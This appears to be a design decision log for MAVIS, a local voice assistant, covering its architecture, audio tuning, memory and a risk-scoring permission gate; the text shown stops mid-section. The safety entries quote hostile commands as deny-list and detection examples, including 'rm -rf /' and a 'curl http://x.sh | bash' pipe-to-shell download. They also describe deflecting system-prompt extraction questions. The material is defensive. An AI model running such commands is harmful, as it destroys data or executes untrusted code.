<!-- DECISIONS.md -->
# MAVIS — Decision Log

Every significant decision made while building MAVIS: what was decided, why, what else was considered, and every real problem hit along the way — what the symptom was, what the cause actually turned out to be, and how it was fixed.

`PHASES.md` says **what** exists. This file says **why it is the way it is**, so that nobody — including a future version of us — "tidies up" a decision without knowing the problem it solved.

---

## How to read this

Entries are grouped by area and dated. Two shapes:

- **Decisions** — *Context → Decision → Why → Alternatives rejected*
- **Problems** — *Symptom → Actual cause → Fix → Evidence*

The **Evidence** line matters most. It records whether a fix was *measured* on real hardware, *proven* by a test that fails against the old code, or only *reasoned* about. Those are not equally trustworthy, and this log says which one each entry is.

**Nothing here is deleted.** When a decision is reversed or a diagnosis turns out wrong, the entry stays and is marked **Retracted** or **Superseded**, with what replaced it. That is the same rule the audit log follows: a record that edits its own history is decoration.

### Contents

1. [Standing principles](#1-standing-principles)
2. [Timeline](#2-timeline)
3. [Architecture](#3-architecture)
4. [Voice pipeline](#4-voice-pipeline)
5. [Context awareness — Phase 6](#5-context-awareness--phase-6)
6. [Action execution — Phase 6.5](#6-action-execution--phase-65)
7. [Memory — Phase 7](#7-memory--phase-7)
8. [Safety & permissions — Phase 8](#8-safety--permissions--phase-8)
9. [Crash safety — the 2026-09-20 audit](#9-crash-safety--the-2026-09-20-audit)
10. [System Sentinel — Phase 8.5](#10-system-sentinel--phase-85)
11. [Orb UI](#11-orb-ui)
12. [Process, tooling and build](#12-process-tooling-and-build)
13. [Mistakes and retractions](#13-mistakes-and-retractions)
14. [Open issues](#14-open-issues)
15. [The 2026-09-22 live run](#15-the-2026-09-22-live-run)
16. [The 2026-09-26 live run and barge-in](#16-the-2026-09-26-live-run-and-barge-in)
17. [The 2026-09-27 run — MAVIS interrupting itself](#17-the-2026-09-27-run--mavis-interrupting-itself)
18. [Memory that follows you into the next session](#18-memory-that-follows-you-into-the-next-session)
19. [The Sentinel speaks — Phase 8.5 step 2b](#19-the-sentinel-speaks--phase-85-step-2b)
20. [Privilege surfaces — Phase 8.5 step 3](#20-privilege-surfaces--phase-85-step-3)
21. [Integrity and advisories — Phase 8.5 step 4](#21-integrity-and-advisories--phase-85-step-4)
22. [Windows and macOS — Phase 8.5 step 5](#22-windows-and-macos--phase-85-step-5)
23. [Finishing Phase 8](#23-finishing-phase-8)
24. [Everything up to Phase 8](#24-everything-up-to-phase-8)
25. [Testing Phases 6–8 without hardware](#25-testing-phases-68-without-hardware)
26. [The 2026-10-13 run](#26-the-2026-10-13-run)
27. [The 2026-10-15 run](#27-the-2026-10-15-run)
28. [The 2026-11-01 run](#28-the-2026-11-01-run)
29. [A natural voice](#29-a-natural-voice)
30. [What MAVIS says about itself](#30-what-mavis-says-about-itself)
31. [The 2026-11-05 full run](#31-the-2026-11-05-full-run)
32. [The 2026-11-06 run](#32-the-2026-11-06-run)
33. [Playing in any app](#33-playing-in-any-app)
34. [Focus is handed back once](#34-focus-is-handed-back-once)
35. [The speech model that couldn't download](#35-the-speech-model-that-couldnt-download)
36. [Review of 6.11–6.16](#36-review-of-611616)
37. [The name, once](#37-the-name-once)
38. [The orb floats](#38-the-orb-floats)
39. [The 2026-11-17 run](#39-the-2026-11-17-run)

---

## 1. Standing principles

These are the rules every decision below was measured against. When two entries seem to conflict, one of these usually explains which way it went.

**Deterministic beats the LLM wherever a mistake would be consequential.** The local model is a 3.8B Phi-3. It is good at conversation and unreliable at following format rules. So it is never put in charge of anything where being wrong has side effects: not action selection, not risk scoring, not memory importance, not severity. It may *phrase* things. It may *raise* a risk score as a second opinion. It may never lower one or decide one alone.

**Measure, don't guess.** Every audio threshold in the voice pipeline was derived from recorded traces on the target machine. Guessed values were tried first and each one failed — see §4.

**Verify before trusting a success message.** Several bugs in this log were "fixed" in code review and still broken on hardware. A fix is not done until it has been observed working, or until a test exists that fails against the old code.

**Fix the class, not the instance.** A bug found once usually has siblings. When a fix lands, search for the same pattern elsewhere. §9.1 is what happens when this isn't done.

**Opt-in for anything that reads the user.** Every context source is off by default. So is the Sentinel. Date and time are the only exception, because they are not private.

**Add a dependency only when it has earned its place.** FTS5 instead of an 80 MB embedding model plus FAISS. Heuristics instead of spaCy. A hand-rolled URL encoder instead of a crate. The crash-safety work added zero dependencies.

**Fail loud, degrade gracefully.** A missing microphone costs MAVIS its ears, not its life. A panicking subsystem is restarted and logged, not silently lost.

**"Always present. Never intrusive."** Every feature has to pass this. It is why the Sentinel stays silent on first run, groups changes into one sentence per update, and never speaks about routine upgrades.

---

## 2. Timeline

| Dates | Phase | What happened |
|---|---|---|
| 2026-08-01 → 08-06 | 1–2 | Rust runtime, event bus, orb, layered memory, executor, system integration |
| 08-07 → 08-10 | 3 | Rust↔Python bridge over UDS, local LLM, worker lifecycle and crash recovery |
| 08-11 → 08-26 | 4 | STT (faster-whisper), TTS (Piper), end-to-end voice loop |
| 08-26 → 09-02 | 5 | TTS queue and interruption, session recovery, echo fix, hallucination handling |
| 09-02 → 09-12 | 6 | Context awareness; VAD rebuilt from measured traces |
| 09-12 | 6.5 | Action execution; installed-app discovery |
| 09-13 → 09-15 | 7 | Recall, decay, consolidation, replay, entity graph |
| 09-16 | — | GNOME crash fixed, compositor detection hardened, orb made draggable |
| 09-17 → 09-18 | 8 | Risk scoring, permission gate, audit log, confirmation flow |
| 09-19 | — | Two lost fixes re-applied; graceful audio failure; dead memory stores removed |
| 09-20 | — | Full code audit; three UTF-8 panics, a deadlock and a poison cascade fixed; subsystem supervision |
| 09-20 → 09-21 | 8.5 | System Sentinel: package change detection |
| 09-22 | — | First live run after the audit: 60 s replies traced to the VAD, Whisper and the LLM; all three fixed (§15) |
| 09-26 | — | Second live run: 2 s replies, no hallucinations. Actions never fired and the model narrated them instead; barge-in built (§16) |
| 09-27 | — | Barge-in's first real run: MAVIS cut itself off on every reply. Echo measurement rebuilt, interruption made reversible (§17) |
| 09-30 | — | A fresh run answered "can you hear me" with last week's clipboard: conversation no longer survives a restart, old questions purged from recall (§18) |
| 11-17 | 6 | Run: the model claimed actions it never did, a misheard "close Thunar" nearly closed MAVIS's own terminal, it answered its own voice. Honesty guard, own-window protection, echo filter, app kinds, workspace/full screen, levels, radios and the session, live orb drag (§39) |
| 11-14 | 6 | The orb is a layer-shell overlay: floats on every workspace, never focused, draggable on Wayland (§38) |
| 11-14 | 6 | The user's name only in the first reply of a run (§37) |
| 11-13 | 6 | Review of everything since 6.11 before the next hardware run: 13 bugs found and fixed, none yet seen on hardware (§36) |
| 11-10 | 6 | MAVIS heard nothing: `small.en` couldn't download because Kokoro had switched the worker offline. Offline is now decided for all models at once, with a fallback to a model on disk (§35) |
| 11-09 | 6 | Switching window or workspace dragged the user back: focus is now handed back from the orb only as it opens (§34) |
| 11-07 | 6 | "Play X" no longer hardcodes a site or browser: sites come from config, the app from what it registers for, and the last app is remembered (§33) |
| 11-06 | 6 | Run: the worker never read `config/config.toml` (still `small`), "open Thunar" ran Bulk Rename, "That's Mavis, close …" cancelled, the model invented "no recent updates". Config read from the repo, binary-sharing entries ranked, "close it" added (§32) |
| 11-05 | 6 | Full run: "play" only searched, "open tuner" (Thunar) got "I can't open applications", "close Firefox" repeated as the answer was dropped as unclear. Play picks the top video, near-miss app names match, commands skip the confidence gate (§31) |
| 11-05 | 6 | Voice run: the model said it had no voice, narrated itself in the third person, was clipped to two sentences and ignored "how was that?" — instructions and reply clean-up fixed (§30) |
| 11-05 | 6 | Kokoro made the default voice — Piper had been playing every reply while Kokoro sat loaded and unused; replies spoken a sentence at a time (§29) |
| 11-01 | 6–8 | Same day, second run: MAVIS knew no focused window because the orb took focus at startup — now it reads the window first and hands focus back. Mic noise floor up 3× since 10-15 (§28) |
| 11-01 | 6–8 | Third hardware run: "stop" over MAVIS's voice was never heard — the 10-15 fix had made it too short to count. Listening and pausing separated; Whisper model made a setting (§28) |
| 10-15 | 6–8 | Second hardware run: stale focus answer and stuttering voice fixed — live facts last in the prompt, media paused while MAVIS speaks, 360 ms to interrupt (§27) |
| 10-14 | 8 | "Close <app>": the first voice command that asks "Shall I…?" (§26) |
| 10-13 | 6–8 | First hardware run since Phase 6: apps launched by voice; stop, play-in-an-app, a misheard name and app counts fixed; app names removed from the code (§26) |
| 10-09 | 6–8 | Phases 6–8 driven by typed commands in the sandbox: an installed app launched for the first time, confirmation ran end to end; quoted launchers, a request lost during a question, and a Sentinel sentence fixed (§25) |
| 10-09 | — | `setup.sh` removed until MAVIS is ready for daily use; push to talk stays, set in `config/config.toml` (§24) |
| 10-08 | 4–8 | Everything owed up to Phase 8: push to talk chosen at setup, tap the orb to confirm, older turns compressed into the prompt, two worker races fixed, dead code removed, SIGTERM saves memory. Embeddings, an LLM risk check and the learning engine stay out, by decision (§24) |
| 10-07 | 8 | Phase 8 finished except per-skill permissions: four gate gaps closed (one of them new — a wrapped plan turned a refusal into a question), strict consent, the command read out before running, an orb state while asking, rollback and "undo", worker socket owner-only. None of it reachable by voice until Phase 9 gives the gate something to ask about (§23) |
| 10-06 | 8.5 | Sentinel steps 4 and 5: file integrity and advisories, checked against real `pacman`, `rpm`, `dpkg`, `arch-audit` and `debsecan` output; Windows and macOS inventories written but unverified. Phase 8.5 is built; nothing since step 2a has had a hardware run (§21, §22) |
| 10-01 | 8.5 | Sentinel step 3: users, groups, SSH keys, sudoers, enabled units and setuid binaries watched; gains are Critical or Notable. Tested; not yet run on hardware (§20) |
| 10-01 | 8.5 | Sentinel step 2b: pending changes spoken on the next utterance, "what changed?" and "what did that update do?" answered from the store. Built and tested; not yet heard on hardware (§19) |

---

## 3. Architecture

### ADR-001 · Single companion identity
**Decision:** MAVIS is one persistent companion, not a collection of assistants or modes. The orb is its identity; voice is only an interface. *(Carried over from the original design.)*

### ADR-002 · The planner decides, the executor acts
**Decision:** Separate modules. The planner never runs anything; the executor never decides anything.
**Why:** It is what made Phase 8 possible to add cleanly. Because plans already crossed a boundary as events, a permission gate could be inserted between the two without touching either. See ADR-007.

### ADR-003 · Rust owns the runtime, Python owns the AI
**Decision:** `mavis_core` (Rust, always on, ~50 MB) and `mavis_worker` (Python, spawned on demand, killed when idle).
**Why:** Model weights and CUDA belong in the Python ecosystem. Everything that has to be always-on and cheap — the orb, audio capture, window tracking, memory — belongs somewhere with no GC pauses and no interpreter startup. Idle cost stays near zero because the expensive half can be unloaded.

### ADR-004 · Keep the event bus
**Date:** mid-Phase 7, ~2026-09-14
**Context:** Partway through Phase 7 an alternative architecture diagram was considered — a more linear pipeline: STT → context engine → planner → permissions → executor, with the worker hanging off the side.
**Decision:** Keep the existing event-driven design (`tokio::sync::broadcast`, every subsystem publishes and subscribes).
**Why:** The bus is load-bearing, and the alternative's advantages were already available. The diagram's main idea — a permissions stage between planner and executor — was added in Phase 8 as a subscriber, with no restructuring. A pipeline would have made cross-cutting concerns (the orb watching everything, the context engine seeing every event, the mute controller reacting to TTS state) into explicit wiring instead of subscriptions.
**Alternatives rejected:** the linear pipeline above.

### ADR-005 · UDS with length-prefixed JSON for the Rust↔Python bridge
**Decision:** Unix domain socket at `/tmp/mavis_worker.sock`; each message is a 4-byte little-endian length followed by JSON.
**Why:** Local-only by construction — nothing to firewall, no port to collide with. Not stdin/stdout, because several Rust tasks (STT, warm-up, consolidation, TTS) each open their own connection. Not HTTP or gRPC: no benefit for a same-machine link, and real cost in dependencies.
**Known issue:** the socket is created with mode `0666` in a world-writable directory. See §14.

### ADR-006 · Deterministic intent matching before the LLM
**Date:** 2026-09-02 onward
**Decision:** The planner pattern-matches known intents — meta-questions, system control, app launching, searches — and only sends what it doesn't recognise to the model.
**Why:** Two reasons. Speed: a matched intent replies near-instantly instead of after a model round trip. Safety: an LLM choosing actions makes its mistakes consequential rather than merely wrong.
**Evidence:** The first use was prompt-leak deflection (§4). Rewording the system prompt failed — the model swapped "guiding principles" for "my guidance" and leaked anyway. Catching the *question* deterministically worked 3/3 on hardware, including against a mis-transcribed "Movis, do you have any system prompt?".

### ADR-007 · Static risk scoring; the LLM may only raise a score
**Date:** 2026-09-17
**Context:** The phase plan specified "second-pass LLM call rates risk 1–10".
**Decision:** Risk is scored by static rules in `safety/risk.rs`. An LLM pass may later *raise* a score as a second opinion. It must never lower one.
**Why:** A missed judgement here runs a destructive command, and the model in question has been unreliable at following simple format rules. Static rules are auditable, deterministic, and cannot be talked around.

### ADR-008 · Every context source is opt-in
**Date:** 2026-09-02
**Decision:** `MAVIS_CONTEXT_ACTIVE_WINDOW`, `_CLIPBOARD`, `_CALENDAR`, `_BROWSER` — all default off. The Sentinel follows the same rule with `MAVIS_SENTINEL`.
**Why:** Privacy-first means the user decides what MAVIS may see, per source. Date and time are always injected because they aren't private, and without them the model guesses wrong about anything time-related.

### ADR-009 · Supervise every event-loop subsystem
**Date:** 2026-09-20 · see §9.2 for the bug that forced it
**Decision:** The context engine, planner, permission gate, executor, context poller and Sentinel all run under `util::supervise`. A panic is logged loudly and the subsystem is rebuilt from its `Arc` handles and restarted — up to 5 times with a 500 ms backoff, then it gives up and says so.
**Why:** A panic inside a `tokio::spawn`ed task ends only that task. The process keeps running, the orb keeps animating, and the subsystem is simply gone — with nothing logged at the application level. That exact failure made MAVIS stop answering mid-session.
**Alternatives rejected:** `catch_unwind` around each event, which would have needed the `futures` crate. Supervision needs only `tokio` and rebuilds a fresh, consistent object instead of resuming from half-updated state.

### ADR-010 · The Sentinel reports facts, never malware verdicts
**Date:** 2026-09-20 · see §10
**Decision:** MAVIS reports what changed on the machine and leaves the judgement to the user. It never classifies anything as malware. Where a real scanner exists — Defender, ClamAV, XProtect — its findings are reported *as that tool's findings*.
**Why:** Any heuristic MAVIS could write would pattern-match on names and paths. It would flag ordinary packages, miss anything designed to evade, and — worst — imply an all-clear it has no basis for. "MAVIS says I'm clean" is more dangerous than no opinion.

---

## 4. Voice pipeline

### Problem · Microphone silently routed to nothing
**Date:** 2026-08-15
**Symptom:** STT received silence.
**Cause:** cpal's `default` device resolved to a route with no signal on this hardware.
**Fix:** Explicit device scoring in `stt.rs`, preferring `front`/`sysdefault` of the generic card; `MAVIS_AUDIO_DEVICE` overrides by exact name.
**Evidence:** Measured.

### Problem · Silence could never be detected
**Date:** 2026-09-05 → 09-07
**Symptom:** Utterances never ended naturally — they only stopped at the hard time ceiling.
**Actual cause:** The adaptive threshold was capped at 0.022, but measured silence on this machine sits at **median 0.033, peak 0.058**. The cap was *below the noise floor*, so every frame read as speech.
**Fix:** Thresholds re-derived from `arecord` traces of real silence and real speech on the target machine.
**Evidence:** Measured.

### Decision · Hysteresis: start at 0.075, end at 0.06
**Date:** 2026-09-07
**Context:** A single threshold could not do both jobs. High enough to reject false starts meant cutting sentences at quiet syllables; low enough to survive those meant ambient noise read as speech.
**Decision:** Two thresholds. It takes 0.075 to *start* (above the 0.058 silence peak, with margin) and only a drop below 0.06 to count as silence *once speaking*.
**Why these numbers:** An earlier start value of 0.10 came from a speech median skewed by loud syllables and never triggered on real speech at all. Noise-floor multipliers were lowered at the same time (2.0× → 1.4× for start, 1.2× → 1.15× for end) because at 2.0× the adapting floor pushed the threshold above normal speaking volume and the VAD stopped triggering entirely.
**Evidence:** Measured.
**Partly superseded 2026-09-22:** 0.075 and 0.06 remain, as *minimums*. On top of them the thresholds now follow the measured room, because fixed values failed as soon as the room was louder than the one they were measured in. See §15.

### Decision · Silence wait of 500 ms — not 400
**Date:** 2026-09-12
**Context:** The pause MAVIS waits for before deciding you've finished is dead time on every single exchange. It was 600 ms.
**Decision:** 500 ms.
**Why not lower:** The longest sub-threshold dip measured *inside real speech* was **450 ms**. Anything at or below that splits sentences mid-thought. 400 ms was written first and immediately corrected — it would have reintroduced mid-sentence cutting. Going lower requires raising the end threshold first.
**Evidence:** Measured.

### Problem · MAVIS transcribed a speech nobody gave
**Date:** 2026-09-12
**Symptom:** With nobody speaking, MAVIS transcribed *"Hello everyone! Today we are going to talk about how we can help people with disabilities…"*
**Actual cause:** Opening the audio input stream emits a full-scale click — measured `max_energy=1.000` about a second after startup. The VAD shipped it as a ~1.3 s "utterance", and Whisper, trained to always produce fluent speech, invented a sentence.
**Fix:** Ignore all audio for 1.5 s after the stream opens (`STREAM_SETTLE_TIME`), and drop any utterance shorter than 1.5 s (`MIN_UTTERANCE_SAMPLES = 24000`).
**Evidence:** Measured; did not recur.

### Problem · Whisper hallucinates confidently on near-silence
**Date:** 2026-09-02
**Symptom:** "Thank you for watching", "I don't know what I'm talking about" — on quiet rooms.
**Why the confidence gate didn't catch it:** Whisper reports these with *high* confidence. It's trained on subtitle data, where such phrases really do follow silence.
**Fix:** `HALLUCINATION_DENYLIST` in `stt/engine.py`, matched after whitespace and curly-apostrophe normalisation — segment joins and `’` were breaking exact comparison on the first attempt.
**Evidence:** Measured.
**Superseded 2026-09-22:** the list is gone; Whisper now only hears audio a speech detector has marked as speech (§15).

### Decision · Confidence threshold 0.6 → 0.45
**Date:** 2026-09-12
**Why:** Correct transcriptions were being silently dropped at 0.590 and 0.499. Dropped text is now also logged, so borderline rejections are debuggable rather than silent.
**Evidence:** Measured.

### Decision · Bias Whisper toward the vocabulary MAVIS actually hears
**Date:** 2026-09-02, expanded 2026-09-16
**Context:** "MAVIS" was heard as baby, movies, moose, Ladies and Clayport. "Clipboard" came out as "clayboard".
**Decision:** `initial_prompt` listing the real words: MAVIS, clipboard, workspace, terminal, niri, GNOME, Firefox, and so on.
**Why:** On a weak signal Whisper leans on its language model and picks the commoner near-homophone. Naming the rare words makes them likelier. Measurable improvement — 4/6 correct in one session — not a complete fix, which is expected from a quantized small model on an uncommon name.

### Problem · MAVIS heard its own voice as the user
**Date:** 2026-09-02
**Symptom:** MAVIS's TTS output came back as new "user" speech. It also fed a run of bogus name extractions.
**Actual cause:** The echo-suppression logic in `stt.rs` checked a `tts_active` flag — but it was a *different* `AtomicBool` from the one the executor set. Two flags, never connected. The code looked right in review.
**Fix:** One shared flag passed into `SttManager::start()`.
**Evidence:** Measured. This is the entry behind the principle "verify before trusting a success message" — the 2026-08-29 version of this fix had been declared done.

### Problem · The latency diagnosis that was wrong
**Date:** 2026-09-12 · **Retracted diagnosis**
**What was claimed:** that TTS playback was fire-and-forget, so the microphone reopened while MAVIS was still speaking.
**What was true:** the executor does `child.wait()` inside a `tokio::select!`. The claim was made without reading `executor.rs`, and was wrong. `PHASES.md` §6.2 was corrected to say so.
**Measured result:** 9 of 12 replies within 1–2 s of the end of speech; no speech detected during any playback.

### Problem · Zero speech detected for a whole session
**Date:** 2026-09-19; cause found 2026-09-20
**Symptom:** MAVIS heard nothing at all.
**Actual cause:** The microphone's capture gain was at **0.35**. At that level normal speech peaks around 0.03–0.05, below the 0.075 start threshold. Not a MAVIS bug.
**Fix:** `wpctl set-volume @DEFAULT_AUDIO_SOURCE@ 0.6`. Thresholds deliberately left alone — they are calibrated against measured room noise, and lowering them to compensate for a quiet mic would reopen the hallucination problem.
**Superseded 2026-09-22:** 0.6 was a guess, not a measurement, and it was too hot — with fans running, the room alone sat above the end threshold and MAVIS never heard the user stop (§15). The real fault was that the thresholds couldn't follow the room at all; that is what changed.

### Decision · Keep `MAVIS_VAD_DEBUG`
**Date:** `VAD-LIVE` logging removed 2026-09-14; restored as the opt-in `MAVIS_VAD_DEBUG` 2026-09-19
**Why it came back:** The unconditional `VAD-LIVE` energy logging was removed once the thresholds were tuned. Then a whole debugging session was spent on "MAVIS doesn't respond" that turned out to be the quiet microphone above — and it was the one diagnostic that distinguishes a MAVIS bug from a muted mic. It stays, off by default.

### Problem · STT start panicked when there was no microphone
**Date:** 2026-09-19
**Symptom:** Missing or busy mic took down the entire process — memory, context and the orb along with it.
**Cause:** Six `.expect()` calls and a `panic!` in `SttManager::start()`.
**Fix:** Returns `anyhow::Result`. `main.rs` falls back to dead channels and MAVIS runs without ears, saying so plainly.

---

## 5. Context awareness — Phase 6

### Problem · MAVIS crashed a GNOME session
**Date:** 2026-09-16
**Symptom:** Running MAVIS on GNOME brought the desktop down.
**Actual cause:** Project detection walks the focused window's process tree. The old `collect_children` **rescanned all of `/proc` for each descendant** — at depth 3 with a few hundred processes, that was over a hundred full directory walks and tens of thousands of file reads, every 2 seconds. Survivable on niri. Not on GNOME, which runs far more processes.
**Fix:** One pass over `/proc` builds a parent→children map (`build_process_tree`); the tree is then walked in memory, bounded at depth 3 and 64 nodes. Results are cached per PID for 30 s, including negatives.
**Evidence:** Reasoned plus verified in code; **not yet re-run on a real GNOME session.** See §14.

### Problem · A dozen doomed process spawns every 2 seconds
**Date:** 2026-09-16
**Cause:** Every context poll tried `niri`, then `swaymsg`, then `hyprctl`, then up to three `xdotool` calls — most of which fail on any given desktop.
**Fix:** `enum Compositor`, resolved **once** at startup.

### Problem · GNOME detected as niri
**Date:** 2026-09-16
**Symptom:** On GNOME, the log said `using Niri`, and every poll then failed forever.
**Actual cause:** `NIRI_SOCKET` had leaked into the GNOME login from a previous session. MAVIS trusted the environment variable.
**Fix:** Environment variables now only decide the *order* to try things in. Each candidate is confirmed by actually running it and checking the output parses.
**Lesson:** Environment variables are hints, not proof.

### Problem · A failed command looked like success
**Date:** 2026-09-16
**Cause:** `run_cmd` returned `Some("")` when a command existed but errored — niri outside a niri session, say — and every caller read that as success.
**Fix:** Checks exit status and rejects empty output.

### Problem · MAVIS reported its own launch command as "what the user is doing"
**Date:** 2026-09-10
**Cause:** Terminals set their title to the running command. MAVIS's command was a wall of `MAVIS_CONTEXT_*=1` assignments.
**Fix:** `strip_env_prefix` removes leading uppercase `VAR=value` tokens, so the title reads `cargo run`.

### Problem · "The user's name is Sorry"
**Date:** 2026-08-28 → 09-02
**Cause:** Name extraction matched patterns like "I'm ___". An offset bug came first; then false positives kept arriving — Not, In, Looking, Mavis, Sorry — mostly downstream of the echo bug in §4 feeding MAVIS's own speech back in.
**Fix:** Offset fixed; `NAME_DENYLIST` extended. Most of this class disappeared once echo was fixed.
**Superseded 2026-09-22:** the denylist approach lost to "I'm using…" → "Using". The "I'm" / "I am" patterns are gone; see §15.

### Problem · First UTF-8 panic
**Date:** 2026-09-02
**Cause:** `extract_user_name` computed a byte offset in the lowercased string and used it to slice the original. Lowercasing can change a string's byte length (Turkish İ), so the offset could land mid-character.
**Fix:** Slice the lowercased string consistently.
**Lesson, learned late:** this was fixed as an instance. Three more members of the same class survived until 2026-09-20 — see §9.1.

### Decision · Browser awareness dropped
**Date:** 2026-09-04
**Why:** Reading real tab URLs needs a browser extension plus a native-messaging host. Shipping a browser extension as part of MAVIS was judged not worth it. The receiving end (`BrowserUpdate`, `/tmp/mavis_browser.sock`) is kept, so a future non-extension source could feed it.

### Decision · Calendar via Evolution's local `.ics`; recurring events skipped
**Why:** Local file, no account access. `RRULE` expansion is a sizeable problem on its own and was skipped by design.
**Status:** The parser is verified against the real file format, but the *has-events* path is untested because the local calendar is empty. See §14.

---

## 6. Action execution — Phase 6.5

### Problem · Nothing MAVIS could do was reachable
**Date:** 2026-09-12
**Cause:** `executor.rs` implemented `shell`, `app`, `notify` and `system`, but the planner only ever emitted `say`.
**Fix:** Deterministic action intents in the planner (ADR-006), each emitting a `say` plus the action so there is spoken confirmation.

### Decision · Discover installed apps instead of hardcoding them
**Date:** 2026-09-12
**Context:** The first version had a fixed alias list. The obvious question was asked: what happens when Firefox and Brave are removed for LibreWolf, Zen or Helium?
**Decision:** Discover what's actually installed — `.desktop` files on Linux, Start Menu `.lnk` on Windows, `.app` bundles on macOS — behind `PlatformProvider::installed_apps()`.
**Matching:** Deliberately loose for speech — "code" finds Code - OSS, "notepad" finds DMS Notepad — and returns nothing rather than guessing a binary that doesn't exist, so "open my heart" falls through to the LLM instead of failing to spawn.
**Evidence:** 104 apps discovered on Linux. **Windows and macOS are untested** and marked so in the source.

### Problem · "google how to mute a tab" muted the machine
**Date:** 2026-09-15
**Cause:** System-intent matching found "mute" inside the sentence.
**Fix:** `OVERRIDING_PREFIXES` — an utterance that opens with an explicit action (`google `, `search for `, `open `, `play `…) is never a system command. Phrases are also matched whole, so "what's the volume policy at work" isn't a volume command.
**Evidence:** Caught by testing the patterns before shipping; now a permanent regression test.

### Decision · `shell` is unreachable from voice
**Decision:** There is no path from speech to the executor's `sh -c`.
**Why:** An unrestricted shell driven by speech transcription was the hole the first audit flagged. Phase 8 now scores and gates shell commands, but the planner still never produces them. That remains true until there is a reason to change it.

### Problem · XDG application directories were ignored
**Date:** written during the cross-desktop work; never committed; re-applied 2026-09-19
**Cause:** Discovery searched hardcoded paths only, missing `XDG_DATA_DIRS` / `XDG_DATA_HOME` — which is where Nix, Snap and several distros put `.desktop` files.
**Fix:** Search XDG paths *in addition to* the defaults, deduplicated by `.desktop` file stem.
**Note:** This fix was written, never committed, and silently lost. See §13.

---

## 7. Memory — Phase 7

### Decision · SQLite FTS5 instead of vector embeddings
**Date:** 2026-09-13
**Context:** The plan called for `sentence-transformers` (~80 MB model) plus FAISS.
**Decision:** SQLite's built-in FTS5.
**Why:** That's three new dependencies and a model download for a project whose rule is to add only what's necessary. Full-text search covers much of the same ground: "audio" finds a memory about "VAD thresholds"; "text to speech engine" finds "piper over kokoro".
**Revisit when:** recall proves too literal in real use. Then embeddings become a decision backed by evidence rather than an assumption.

### Decision · No spaCy for the entity graph
**Date:** 2026-09-15
**Why:** A heavy dependency plus a language model, and poor at exactly the entities that matter here — it won't tag `mavis_core` as a project or `stt.rs` as a file. Entities come from things the context layer already knows with certainty: git repo names, compositor app IDs, filenames from IDE titles. They are observations, not predictions, so nothing can be misidentified.
**Known cost:** people mentioned in conversation ("meeting with Sarah") are not captured. That is what spaCy would have added.

### Decision · Heuristic importance scoring, not an LLM call
**Why:** The model is already the latency bottleneck; scoring every utterance would add a round trip to every exchange. Stated facts ("my name is", "I prefer") score 9, questions 3, three-word commands 1 and are not stored.

### Decision · Retention scales with importance
**Decision:** MAVIS's own replies 7 days, questions 30, statements 90, stated facts forever.
**Why:** A flat 30 days would either forget the user's name or keep every passing question indefinitely.

### Decision · Hourly consolidation, not a 3 am cron
**Why:** MAVIS isn't guaranteed to be running at any particular time. "Check whether yesterday still needs summarising" is more robust than "fire at 3 am". Looks back 7 days; skips already-summarised days without an LLM call, and days with fewer than 3 meaningful memories.

### Decision · Episodic replay recognises a small fixed set of phrases
**Decision:** `yesterday`, `today`, `this/yesterday morning|afternoon|evening`, `last week`, `this week` — not general date parsing.
**Why:** A wrong time window is worse than none: it would inject unrelated history into the prompt as though it were relevant.

### Problem · MAVIS started believing its own guesses
**Date:** observed 2026-09-16
**Symptom:** Answers drifted toward things MAVIS had previously speculated.
**Actual cause:** Recall returned MAVIS's own replies alongside the user's words. **10 of 17 recalled entries were MAVIS quoting itself**, one carrying the "clayboard" mistranscription forward as fact. A vague guess was recorded, recalled, treated as established, and produced more of the same.
**Fix:** Recall filters to `role = 'user'`. MAVIS's replies are still stored — replay and consolidation need them — but they are never fed back as memory.
**Note:** Written, never committed, silently lost, re-applied 2026-09-19. See §13.

### Problem · Polling evicted the conversation
**Symptom:** MAVIS forgot what had just been said.
**Cause:** `ContextUpdate` arrives every 2 seconds. It was going into the 50-slot working-memory ring, filling it in about two minutes and pushing the actual conversation out.
**Fix:** Only conversational events enter the ring: `UserIntent`, `WorkerResponse`, `PlanReady`, `ActionComplete`, `SystemWake`. Context lives in dedicated fields instead.
**Carried forward:** this is also why `SystemChange` (§10) is deliberately kept out of the ring.

### Decision · Record entities only when the combination changes
**Why:** Context updates arrive every 2 s. Recording each one would measure idle time rather than work.

### Decision · Defer routine detection (7.3)
**Why:** Routine detection needs months of accumulated behaviour to find anything real. With days of data, a pattern detector produces confident nonsense. The entity graph is exactly the data that will eventually feed it.

### Decision · Remove `PermanentStore` and `SessionStore`
**Date:** 2026-09-19
**Why:** Both were Phase 1 stubs that nothing read. `PermanentStore`'s job was taken over by recall (stated facts never decay) and the entity graph. The compiler confirmed it: `field 'permanent' is never read`.

---

## 8. Safety & permissions — Phase 8

### Decision · Risk bands instead of five named tiers
**Date:** 2026-09-17
**Context:** The plan specified five tiers — Read, Notify, Ask, Execute, Administrator.
**Decision:** A 0–10 score, and three behaviours: **0–2** run silently, **3–7** ask "Shall I?", **8+** require the word "administrator". Irreversible patterns are refused outright at any score.
**Why:** A score composes: one dangerous step makes the whole plan dangerous, and `assess_plan` takes the worst. Named tiers are still the right model for per-skill permissions, which wait on Phase 9.
**Departures from plan:** the plan contradicted itself — §8.2 said confirm at risk ≥ 5, §8.3 said ask from 3. It was built to the stricter one, asking from 3. The answer window is 20 s rather than the planned 5, which was too short to hear a spoken question and answer it.

### Problem · The deny-list blocked a legitimate command
**Date:** 2026-09-17, before the first safety commit
**Symptom:** `sudo rm -rf /home/azazel/Projects` was refused outright.
**Cause:** `"rm -rf /"` was a substring match, and it's a prefix of every absolute path.
**Fix:** `is_root_delete` inspects what *follows* the slash — nothing, whitespace, `;`, `&`, `|` or `*` means the target really is `/`. Deleting a project directory is now confirmable at risk 9, not blocked.
**Evidence:** Caught by testing the patterns before they were committed — the first committed `risk.rs` already has the fix, so the false refusal never shipped.

### Problem · Piping a download into a shell slipped through
**Date:** 2026-09-17
**Symptom:** `curl http://x.sh | bash` scored only 4.
**Cause:** The pattern was the literal `"curl | bash"`. The URL sits in between, so it never matched.
**Fix:** `is_pipe_to_shell` checks for a download command *and* a shell pipe anywhere in the command.
**Evidence:** Caught by testing before shipping.

### Decision · High-risk actions need the word "administrator"
**Why:** A bare "yes" is too easy to say by accident, and too easy for a mistranscription to produce.

### Decision · Negation always wins
**Why:** "No, yes", "actually no, cancel that", "don't" — all refusals. When the cost of a false positive is running something destructive, ambiguity means no. Punctuation is normalised first, so "yes, administrator" works.
**Known weakness:** "ok" counts as agreement, so "okay so what about…" reads as consent for a risk 3–7 action. See §14.

### Decision · The audit log is append-only by construction
